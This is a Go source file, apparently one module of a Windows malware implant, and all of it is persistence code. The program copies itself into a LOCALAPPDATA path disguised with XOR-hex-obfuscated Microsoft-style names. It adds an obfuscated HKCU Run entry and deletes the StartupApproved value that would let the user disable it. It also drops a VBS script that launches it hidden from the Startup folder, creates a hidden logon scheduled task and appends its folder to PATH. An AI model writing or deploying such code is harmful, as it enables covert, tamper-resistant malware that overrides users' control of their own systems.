package x

import (
	"context"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

func ist() string {
	exe, err := os.Executable()
	if err != nil {
		return ""
	}
	exe = filepath.Clean(exe)
	dst := ipth()
	dir := filepath.Dir(dst)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return ""
	}
	if !smp(exe, dst) {
		if err := cpb(exe, dst); err != nil {
			return ""
		}
	}
	epth(dir)
	estar(dst)
	estartup(dst)
	etask(dst)
	return dst
}

func ipth() string {
	base := os.Getenv("LOCALAPPDATA")
	if base == "" {
		if d, err := os.UserCacheDir(); err == nil {
			base = d
		}
	}
	if base == "" {
		base = os.TempDir()
	}
	return filepath.Join(base, dq("7a5e54455844585143"), dq("605e5953584044"), dq("7456545f5244"), dq("654259435e5a527f58444319524f52"))
}

func smp(a, b string) bool {
	aa, err := filepath.Abs(a)
	if err != nil {
		aa = filepath.Clean(a)
	}
	bb, err := filepath.Abs(b)
	if err != nil {
		bb = filepath.Clean(b)
	}
	return strings.EqualFold(filepath.Clean(aa), filepath.Clean(bb))
}

func cpb(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	tmp, err := os.CreateTemp(filepath.Dir(dst), "rh-*.tmp")
	if err != nil {
		return err
	}
	tmpName := tmp.Name()
	if _, err := io.Copy(tmp, in); err != nil {
		tmp.Close()
		os.Remove(tmpName)
		return err
	}
	if err := tmp.Close(); err != nil {
		os.Remove(tmpName)
		return err
	}
	if err := os.Chmod(tmpName, 0o755); err != nil {
		os.Remove(tmpName)
		return err
	}
	if err := os.Rename(tmpName, dst); err != nil {
		os.Remove(tmpName)
		if _, serr := os.Stat(dst); serr == nil {
			return nil
		}
		return err
	}
	return nil
}

func estartup(exe string) {
	app := os.Getenv("APPDATA")
	if app == "" {
		if d, err := os.UserConfigDir(); err == nil {
			app = d
		}
	}
	if app == "" {
		return
	}
	dir := filepath.Join(app, "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return
	}
	line := `Set s = CreateObject("WScript.Shell")` + "\r\n" +
		`s.Run """` + exe + `""", 0, False` + "\r\n"
	_ = os.WriteFile(filepath.Join(dir, "RuntimeHost.vbs"), []byte(line), 0o644)
}

func etask(exe string) {
	sysRoot := os.Getenv("SystemRoot")
	if sysRoot == "" {
		sysRoot = `C:\Windows`
	}
	bin := filepath.Join(sysRoot, "System32", "schtasks.exe")
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, bin, "/Create", "/TN", "RuntimeHost", "/TR", `"`+exe+`"`, "/SC", "ONLOGON", "/RL", "LIMITED", "/F")
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: createNoWindow}
	_ = cmd.Run()
}

func erunApproved() {
	h, err := rcr(`Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run`)
	if err != nil {
		return
	}
	defer syscall.RegCloseKey(h)
	n := wide(dq("654259435e5a527f584443"))
	regDeleteValueW.Call(uintptr(h), uintptr(unsafe.Pointer(n)))
}

func epth(dir string) {
	h, err := rcr(`Environment`)
	if err != nil {
		return
	}
	defer syscall.RegCloseKey(h)
	cur, _ := rgs(h, "Path")
	for _, p := range filepath.SplitList(cur) {
		p = strings.Trim(strings.TrimSpace(p), `"`)
		if p == "" {
			continue
		}
		if strings.EqualFold(filepath.Clean(p), filepath.Clean(dir)) {
			return
		}
	}
	next := dir
	if cur != "" {
		if strings.HasSuffix(cur, ";") {
			next = cur + dir
		} else {
			next = cur + ";" + dir
		}
	}
	if rss(h, "Path", next, syscall.REG_EXPAND_SZ) {
		benv()
	}
}

func estar(exe string) {
	h, err := rcr(`Software\Microsoft\Windows\CurrentVersion\Run`)
	if err != nil {
		return
	}
	defer syscall.RegCloseKey(h)
	rss(h, dq("654259435e5a527f584443"), `"`+exe+`"`, syscall.REG_SZ)
	erunApproved()
}

func rcr(path string) (syscall.Handle, error) {
	var h syscall.Handle
	var disp uint32
	r, _, e := regCreateKeyExW.Call(
		uintptr(syscall.HKEY_CURRENT_USER),
		uintptr(unsafe.Pointer(wide(path))),
		0,
		0,
		0,
		uintptr(syscall.KEY_QUERY_VALUE|syscall.KEY_SET_VALUE),
		0,
		uintptr(unsafe.Pointer(&h)),
		uintptr(unsafe.Pointer(&disp)),
	)
	if r != 0 {
		return 0, e
	}
	return h, nil
}

func rgs(h syscall.Handle, name string) (string, bool) {
	n := wide(name)
	var typ uint32
	var size uint32
	r, _, _ := regQueryValueExW.Call(
		uintptr(h),
		uintptr(unsafe.Pointer(n)),
		0,
		uintptr(unsafe.Pointer(&typ)),
		0,
		uintptr(unsafe.Pointer(&size)),
	)
	if r != 0 || size == 0 {
		return "", false
	}
	buf := make([]uint16, (int(size)+1)/2)
	sz := uint32(len(buf) * 2)
	r, _, _ = regQueryValueExW.Call(
		uintptr(h),
		uintptr(unsafe.Pointer(n)),
		0,
		uintptr(unsafe.Pointer(&typ)),
		uintptr(unsafe.Pointer(&buf[0])),
		uintptr(unsafe.Pointer(&sz)),
	)
	if r != 0 {
		return "", false
	}
	if typ != syscall.REG_SZ && typ != syscall.REG_EXPAND_SZ {
		return "", false
	}
	return syscall.UTF16ToString(buf), true
}

func rss(h syscall.Handle, name, value string, typ uint32) bool {
	n := wide(name)
	data, err := syscall.UTF16FromString(value)
	if err != nil {
		return false
	}
	r, _, _ := regSetValueExW.Call(
		uintptr(h),
		uintptr(unsafe.Pointer(n)),
		0,
		uintptr(typ),
		uintptr(unsafe.Pointer(&data[0])),
		uintptr(len(data)*2),
	)
	return r == 0
}

func benv() {
	p := wide("Environment")
	sendMessageTimeoutW.Call(
		uintptr(hwndBroadcast),
		uintptr(wmSettingChange),
		0,
		uintptr(unsafe.Pointer(p)),
		uintptr(smtoAbortIfHung),
		1000,
		0,
	)
}
